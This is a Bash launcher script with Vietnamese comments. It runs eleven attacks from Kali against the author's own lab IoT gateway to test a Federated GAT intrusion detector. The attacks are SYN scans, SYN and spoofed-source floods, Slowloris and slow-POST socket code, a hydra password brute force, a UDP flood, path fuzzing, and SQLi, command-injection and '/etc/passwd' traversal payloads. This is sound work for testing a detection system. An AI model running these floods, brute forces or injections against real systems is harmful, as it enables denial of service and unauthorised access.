#!/usr/bin/env bash
#
# ============================================================================
#  TNver5 - Kali Linux Attack Scenario Launcher
# ============================================================================
#  Mô phỏng tấn công từ máy Kali vào Edge IoT Gateway (TNver5) để kiểm thử
#  hệ thống phát hiện Federated GAT. Mỗi kịch bản map 1-1 với 1 class mà
#  mô hình / gateway sẽ nhận diện.
#
#  BẢN ĐỒ TẤN CÔNG -> CLASS PHÁT HIỆN
#  ---------------------------------------------------------------------------
#   TẦNG L3/L4  (CẦN bật Scapy sniffer trên máy Windows chạy edge:
#                TNVER5_ENABLE_SCAPY=1 + quyền Admin + Npcap)
#     1) nmap -sS ................. Reconnaissance   (base class 3)
#     2) hping3 -S --flood ........ DoS              (base class 2)
#     3) hping3 -S --rand-source .. DDoS             (base class 1)
#
#   TẦNG L7 ỨNG DỤNG (KHÔNG cần Admin/Npcap, luôn chạy được, bắt tại Gateway)
#     4) nmap -sT / -sV ........... Reconnaissance   (user-space probe)
#     5) Slowloris ................ Slowloris half-open  -> pool 503
#     6) Slow POST ................ Slow POST body       -> buffer 503
#     7) hydra bruteforce ......... Auth brute force     -> 401 -> 423 Locked
#     8) UDP sensor flood ......... UDP queue overflow   -> drop + CPU load
#     9) gobuster/ffuf fuzzing .... Endpoint 404 fuzzing -> 429
#    10) SQLi/CMDi/LFI injection .. App injection 500
#    11) HTTP L7 flood ........... HTTP compute flood   -> 503
#
#  CÁCH DÙNG:
#     chmod +x kali_attack_scenarios.sh
#     sudo ./kali_attack_scenarios.sh                 # menu tương tác
#     sudo ./kali_attack_scenarios.sh -t 192.168.1.50 -p 9001 -a all
#     sudo ./kali_attack_scenarios.sh -t 192.168.1.50 -p 9001 -a 7
#
#  LƯU Ý QUAN TRỌNG:
#   - TARGET = địa chỉ IP LAN của MÁY WINDOWS đang chạy edge client (không
#     phải 10.0.x.x - đó chỉ là nhãn subnet nội bộ trong flow record).
#   - PORT:  9001 = Smart Home (client1)
#            9002 = Smart Factory (client2)
#            9003 = Smart Hospital (client3)
#   - IP của Kali KHÔNG được nằm trong dải 10.0.x.x: Scapy sniffer coi 10.0.*
#     là thiết bị IoT nội bộ và bỏ qua, nên L3/L4 sẽ không kích hoạt.
#   - Chỉ dùng trên hệ thống lab của chính bạn (đồ án TNver5). Đây là kiểm
#     thử bảo mật có thẩm quyền.
# ============================================================================

set -uo pipefail

# ---------------------------------------------------------------------------
# Cấu hình mặc định (có thể override bằng tham số dòng lệnh)
# ---------------------------------------------------------------------------
TARGET="172.16.1.1"        # IP máy Windows (adapter VMware cùng mạng Kali 172.16.1.x)
PORT="9001"                # 9001 | 9002 | 9003
ACTION=""                  # rỗng = hiện menu; hoặc 1..11 | all
IFACE="eth0"               # interface Kali (máy bạn: eth0, 172.16.1.13/24)

C_RST="\033[0m"; C_GRN="\033[1;32m"; C_YEL="\033[1;33m"; C_RED="\033[1;31m"; C_CYN="\033[1;36m"

log()  { echo -e "${C_CYN}[*]${C_RST} $*"; }
ok()   { echo -e "${C_GRN}[+]${C_RST} $*"; }
warn() { echo -e "${C_YEL}[!]${C_RST} $*"; }
err()  { echo -e "${C_RED}[x]${C_RST} $*"; }

# ---------------------------------------------------------------------------
# Tham số dòng lệnh
# ---------------------------------------------------------------------------
usage() {
  grep '^#' "$0" | sed 's/^#//'
  echo
  echo "Tùy chọn: -t <TARGET_IP>  -p <PORT>  -a <1..11|all>  -i <iface>"
  exit 0
}

while getopts "t:p:a:i:h" opt; do
  case "$opt" in
    t) TARGET="$OPTARG" ;;
    p) PORT="$OPTARG" ;;
    a) ACTION="$OPTARG" ;;
    i) IFACE="$OPTARG" ;;
    h) usage ;;
    *) usage ;;
  esac
done

BASE="http://${TARGET}:${PORT}"

# ---------------------------------------------------------------------------
# Kiểm tra công cụ (Kali thường có sẵn; cài phần thiếu)
# ---------------------------------------------------------------------------
need() {
  if ! command -v "$1" >/dev/null 2>&1; then
    warn "Thiếu '$1'. Cài bằng: sudo apt-get install -y $2"
    return 1
  fi
  return 0
}

check_deps() {
  log "Kiểm tra công cụ Kali..."
  need nmap nmap           || true
  need hping3 hping3        || true
  need hydra hydra          || true
  need slowhttptest slowhttptest || true
  need gobuster gobuster    || true
  need curl curl            || true
  need ab apache2-utils     || true
  command -v sqlmap >/dev/null 2>&1 && ok "sqlmap sẵn sàng (tùy chọn)" || warn "sqlmap chưa có (tùy chọn): sudo apt-get install -y sqlmap"
  echo
}

preflight() {
  log "Mục tiêu: ${BASE}  (iface=${IFACE:-default})"
  if curl -s -m 3 -o /dev/null -w "%{http_code}" "${BASE}/iot/status" | grep -q "200"; then
    ok "Gateway phản hồi 200 OK tại ${BASE}/iot/status"
  else
    warn "Chưa thấy 200 OK từ ${BASE}/iot/status. Kiểm tra IP/PORT, firewall Windows, và edge client đã chạy chưa."
  fi
  echo
}

# ===========================================================================
# 1) nmap -sS  -> Reconnaissance (L3/L4, cần Scapy sniffer bật)
# ===========================================================================
atk_1_syn_scan() {
  log "[1] nmap -sS Stealth SYN Scan -> class Reconnaissance"
  command -v nmap >/dev/null || { err "cần nmap"; return; }
  sudo nmap -sS -Pn -n -p "${PORT},9001-9003,80,443,22" -T4 "${TARGET}"
  ok "Xong. Mong đợi: Scapy sniffer phát hiện SYN/RST burst -> Reconnaissance."
}

# ===========================================================================
# 2) hping3 -S --flood  -> DoS (single-source SYN flood, L3/L4)
# ===========================================================================
atk_2_syn_flood_dos() {
  log "[2] hping3 -S --flood (1 nguồn) -> class DoS   (Ctrl+C để dừng)"
  command -v hping3 >/dev/null || { err "cần hping3"; return; }
  local ifopt=""; [ -n "$IFACE" ] && ifopt="-I $IFACE"
  sudo timeout 20 hping3 -S -p "${PORT}" --flood $ifopt "${TARGET}"
  ok "Xong 20s. Mong đợi: >=20 SYN half-open 1 nguồn -> DoS (state 3.78)."
}

# ===========================================================================
# 3) hping3 -S --rand-source --flood  -> DDoS (multi-source SYN flood)
# ===========================================================================
atk_3_syn_flood_ddos() {
  log "[3] hping3 -S --rand-source --flood (đa nguồn giả) -> class DDoS   (Ctrl+C để dừng)"
  command -v hping3 >/dev/null || { err "cần hping3"; return; }
  local ifopt=""; [ -n "$IFACE" ] && ifopt="-I $IFACE"
  sudo timeout 20 hping3 -S -p "${PORT}" --flood --rand-source $ifopt "${TARGET}"
  ok "Xong 20s. Mong đợi: >=25 SYN từ >=6 IP giả -> DDoS (state 3.52)."
}

# ===========================================================================
# 4) nmap -sT / -sV  -> Reconnaissance (user-space probe, không cần Scapy)
# ===========================================================================
atk_4_connect_scan() {
  log "[4] nmap -sT/-sV connect+banner probe -> Reconnaissance (bắt tại Gateway user-space)"
  command -v nmap >/dev/null || { err "cần nmap"; return; }
  nmap -sT -Pn -n -p "${PORT}" "${TARGET}"
  nmap -sV -Pn -n -p "${PORT}" --version-intensity 5 "${TARGET}"
  ok "Xong. Mong đợi: >=3 connect-close/non-HTTP probe trong 5s -> recon flow (state 1.5)."
}

# ===========================================================================
# 5) Slowloris  -> Slowloris half-open -> pool 503
# ===========================================================================
atk_5_slowloris() {
  log "[5] Slowloris (giữ header dở dang) -> cạn Connection Pool -> 503"
  if command -v slowhttptest >/dev/null; then
    slowhttptest -c 60 -H -g -o /tmp/tnver5_slowloris \
      -i 10 -r 40 -t GET -u "${BASE}/iot/status" -x 24 -p 3
  else
    warn "Không có slowhttptest, dùng phương án bash giữ 60 socket header dở dang 30s."
    _bash_slowloris 60 30
  fi
  ok "Mong đợi: conn_pool_pct>=80%, /iot/status trả 503, flow Slowloris (state 8.0)."
}

_bash_slowloris() {
  local n="$1" secs="$2" i
  for i in $(seq 1 "$n"); do
    ( exec 3<>"/dev/tcp/${TARGET}/${PORT}" 2>/dev/null || exit
      printf 'GET /iot/status HTTP/1.1\r\nHost: %s\r\nX-a: b\r\n' "$TARGET" >&3
      for _ in $(seq 1 "$secs"); do printf 'X-pad: keep\r\n' >&3 2>/dev/null || break; sleep 1; done
      exec 3>&- ) &
  done
  log "Đang giữ ${n} kết nối chậm trong ${secs}s..."; wait
}

# ===========================================================================
# 6) Slow POST  -> Slow POST body -> body buffer 503
# ===========================================================================
atk_6_slow_post() {
  log "[6] Slow POST body (nhỏ giọt body) -> cạn Body Buffer -> 503"
  if command -v slowhttptest >/dev/null; then
    slowhttptest -c 40 -B -g -o /tmp/tnver5_slowpost \
      -i 10 -r 40 -s 8192 -t POST -u "${BASE}/iot/telemetry" -x 24 -p 3
  else
    warn "Không có slowhttptest, dùng phương án bash nhỏ giọt body 30s."
    _bash_slowpost 24 30
  fi
  ok "Mong đợi: body_buffer_pct>=80%, 503 body_buffer_exhausted, flow Slow POST (state 10.0)."
}

_bash_slowpost() {
  local n="$1" secs="$2" i
  for i in $(seq 1 "$n"); do
    ( exec 3<>"/dev/tcp/${TARGET}/${PORT}" 2>/dev/null || exit
      printf 'POST /iot/telemetry HTTP/1.1\r\nHost: %s\r\nContent-Length: 65536\r\n\r\nabc' "$TARGET" >&3
      for _ in $(seq 1 "$secs"); do printf 'x' >&3 2>/dev/null || break; sleep 1; done
      exec 3>&- ) &
  done
  log "Đang nhỏ giọt ${n} body POST trong ${secs}s..."; wait
}

# ===========================================================================
# 7) hydra bruteforce  -> 401 -> 423 Account Locked
# ===========================================================================
atk_7_bruteforce() {
  log "[7] Credential brute force trên /iot/login -> 401 -> 423 Locked"
  local wl="/tmp/tnver5_pass.txt"
  printf '%s\n' admin 123456 password root letmein toor 12345678 qwerty iot 1234 admin123 default > "$wl"
  if command -v hydra >/dev/null; then
    # Gateway coi 401 là thất bại; chuỗi "unauthorized" xuất hiện trong body 401.
    hydra -l iot_admin -P "$wl" -s "${PORT}" -t 16 -f \
      "${TARGET}" http-post-form \
      "/iot/login:username=^USER^&password=^PASS^:unauthorized" || true
  else
    warn "Không có hydra, dùng curl bắn 18 lần mật khẩu yếu."
    local i
    for i in $(seq 0 17); do
      curl -s -m 3 -o /dev/null -w "attempt_%{http_code}\n" \
        -X POST "${BASE}/iot/login" \
        -H 'Content-Type: application/json' \
        -d "{\"username\":\"admin\",\"password\":\"wrong_${i}\"}"
    done
  fi
  ok "Mong đợi: >=15 lần 401 trong 5s -> 423 account_locked; mật khẩu yếu -> compromised; flow state 7.0."
}

# ===========================================================================
# 8) UDP sensor flood  -> UDP queue overflow -> drop + CPU load
# ===========================================================================
atk_8_udp_flood() {
  log "[8] UDP sensor flood vào cổng UDP ${PORT} -> queue overflow (Ctrl+C để dừng)"
  if command -v hping3 >/dev/null; then
    local ifopt=""; [ -n "$IFACE" ] && ifopt="-I $IFACE"
    sudo timeout 15 hping3 --udp -p "${PORT}" --flood -d 32 $ifopt "${TARGET}"
  else
    warn "Không có hping3, dùng bash /dev/udp bắn 3000 datagram."
    local i
    for i in $(seq 1 3000); do printf 'sensor_burst_payload_0123456789' >"/dev/udp/${TARGET}/${PORT}" 2>/dev/null; done
  fi
  ok "Mong đợi: telemetry_drop_pct>=35%, cpu_load_pct cao, flow UDP overflow (state 9.0)."
}

# ===========================================================================
# 9) gobuster/ffuf fuzzing  -> Endpoint 404 fuzzing -> 429
# ===========================================================================
atk_9_fuzzing() {
  log "[9] Endpoint fuzzing (quét path lạ) -> 404 storm -> 429"
  local wl="/tmp/tnver5_dirs.txt"
  printf '%s\n' admin backup config.php .env api v1 debug shell wp-login phpmyadmin \
    secret test old db dump login.bak console manage status.old hidden flag data \
    private internal root etc passwd actuator metrics swagger > "$wl"
  if command -v gobuster >/dev/null; then
    gobuster dir -u "${BASE}" -w "$wl" -t 30 -q -s 200,301,302,403,404,429 -b "" || true
  elif command -v ffuf >/dev/null; then
    ffuf -u "${BASE}/FUZZ" -w "$wl" -t 30 -mc all || true
  else
    warn "Không có gobuster/ffuf, dùng curl quét 40 path lạ."
    local i
    for i in $(seq 1 40); do
      curl -s -m 3 -o /dev/null -w "%{http_code} " "${BASE}/unknown_path_${i}"
    done; echo
  fi
  ok "Mong đợi: >=25 lần 404 trong 5s -> 429 api_quota_exhausted, flow fuzzing (state 11.0)."
}

# ===========================================================================
# 10) SQLi/CMDi/LFI/XSS injection  -> App injection 500
# ===========================================================================
atk_10_injection() {
  log "[10] Injection (SQLi/CMDi/LFI/XSS) trên /iot/query -> 500"
  local payloads=(
    "test' OR '1'='1"
    "1 UNION SELECT username,password FROM users--"
    "; cat /etc/passwd"
    "../../../../etc/passwd"
    "<script>alert(1)</script>"
    "1; whoami"
    "' OR SLEEP(5)--"
    "1 AND benchmark(1000000,md5(1))"
  )
  local p
  for p in "${payloads[@]}"; do
    curl -s -G -m 3 -o /dev/null -w "query q=[%{http_code}]\n" \
      "${BASE}/iot/query" --data-urlencode "q=${p}"
  done
  # Lặp thêm để vượt ngưỡng >=6 hit/5s
  for p in "${payloads[@]:0:4}"; do
    curl -s -G -m 3 -o /dev/null -w "config q=[%{http_code}]\n" \
      "${BASE}/iot/config" --data-urlencode "q=${p}"
  done
  if command -v sqlmap >/dev/null; then
    log "    (tùy chọn) sqlmap tự động hóa trên /iot/query?q="
    sqlmap -u "${BASE}/iot/query?q=1" --batch --level=1 --risk=1 --flush-session >/dev/null 2>&1 || true
  fi
  ok "Mong đợi: HTTP 500 integrity_parser_error, injection_hits_5s>=6, flow state 12.0."
}

# ===========================================================================
# 11) HTTP L7 flood  -> HTTP compute flood -> 503
# ===========================================================================
atk_11_http_flood() {
  log "[11] HTTP L7 burst flood trên /iot/telemetry -> 503 Overloaded"
  if command -v ab >/dev/null; then
    ab -n 400 -c 40 -s 5 "${BASE}/iot/telemetry" 2>/dev/null | grep -E "Complete|Non-2xx|Requests per second" || true
  else
    warn "Không có ab, dùng curl song song (xargs) bắn 300 request."
    seq 1 300 | xargs -P 40 -I{} curl -s -m 3 -o /dev/null "${BASE}/iot/telemetry"
  fi
  ok "Mong đợi: >=60 req/5s -> 503 (HTTP compute flood, state 13.0)."
}

# ---------------------------------------------------------------------------
# Chạy toàn bộ tuần tự
# ---------------------------------------------------------------------------
run_all() {
  warn "Chạy TẤT CẢ 11 kịch bản tuần tự. Mỗi kịch bản cách nhau ~6s để graph window flush."
  for f in atk_1_syn_scan atk_2_syn_flood_dos atk_3_syn_flood_ddos atk_4_connect_scan \
           atk_5_slowloris atk_6_slow_post atk_7_bruteforce atk_8_udp_flood \
           atk_9_fuzzing atk_10_injection atk_11_http_flood; do
    echo; "$f"; echo; sleep 6
  done
  ok "Hoàn tất toàn bộ chuỗi tấn công."
}

dispatch() {
  case "$1" in
    1)  atk_1_syn_scan ;;    2)  atk_2_syn_flood_dos ;;  3)  atk_3_syn_flood_ddos ;;
    4)  atk_4_connect_scan ;; 5) atk_5_slowloris ;;      6)  atk_6_slow_post ;;
    7)  atk_7_bruteforce ;;  8)  atk_8_udp_flood ;;      9)  atk_9_fuzzing ;;
    10) atk_10_injection ;;  11) atk_11_http_flood ;;    all) run_all ;;
    *)  err "Lựa chọn không hợp lệ: $1" ;;
  esac
}

menu() {
  while true; do
    echo
    echo -e "${C_CYN}===== TNver5 Kali Attack Launcher =====${C_RST}"
    echo "  Target: ${BASE}    iface: ${IFACE:-default}"
    echo "  --- L3/L4 (cần Scapy sniffer bật trên edge) ---"
    echo "   1) nmap -sS SYN scan        -> Reconnaissance"
    echo "   2) hping3 SYN flood         -> DoS"
    echo "   3) hping3 SYN flood randsrc -> DDoS"
    echo "  --- L7 ứng dụng (luôn chạy được) ---"
    echo "   4) nmap -sT/-sV probe       -> Reconnaissance"
    echo "   5) Slowloris                -> pool 503"
    echo "   6) Slow POST                -> buffer 503"
    echo "   7) Hydra bruteforce         -> 423 Locked"
    echo "   8) UDP flood                -> queue overflow"
    echo "   9) Fuzzing (gobuster)       -> 429"
    echo "  10) Injection (SQLi/CMDi)    -> 500"
    echo "  11) HTTP L7 flood            -> 503"
    echo "  --------------------------------------"
    echo "   a) Chạy TẤT CẢ      c) Đổi target/port      q) Thoát"
    read -rp "Chọn: " choice
    case "$choice" in
      a|A) run_all ;;
      c|C) read -rp "Target IP: " TARGET; read -rp "Port (9001/9002/9003): " PORT; BASE="http://${TARGET}:${PORT}" ;;
      q|Q) exit 0 ;;
      *)   dispatch "$choice" ;;
    esac
  done
}

# ---------------------------------------------------------------------------
# Main
# ---------------------------------------------------------------------------
check_deps
preflight
if [ -n "$ACTION" ]; then
  dispatch "$ACTION"
else
  menu
fi
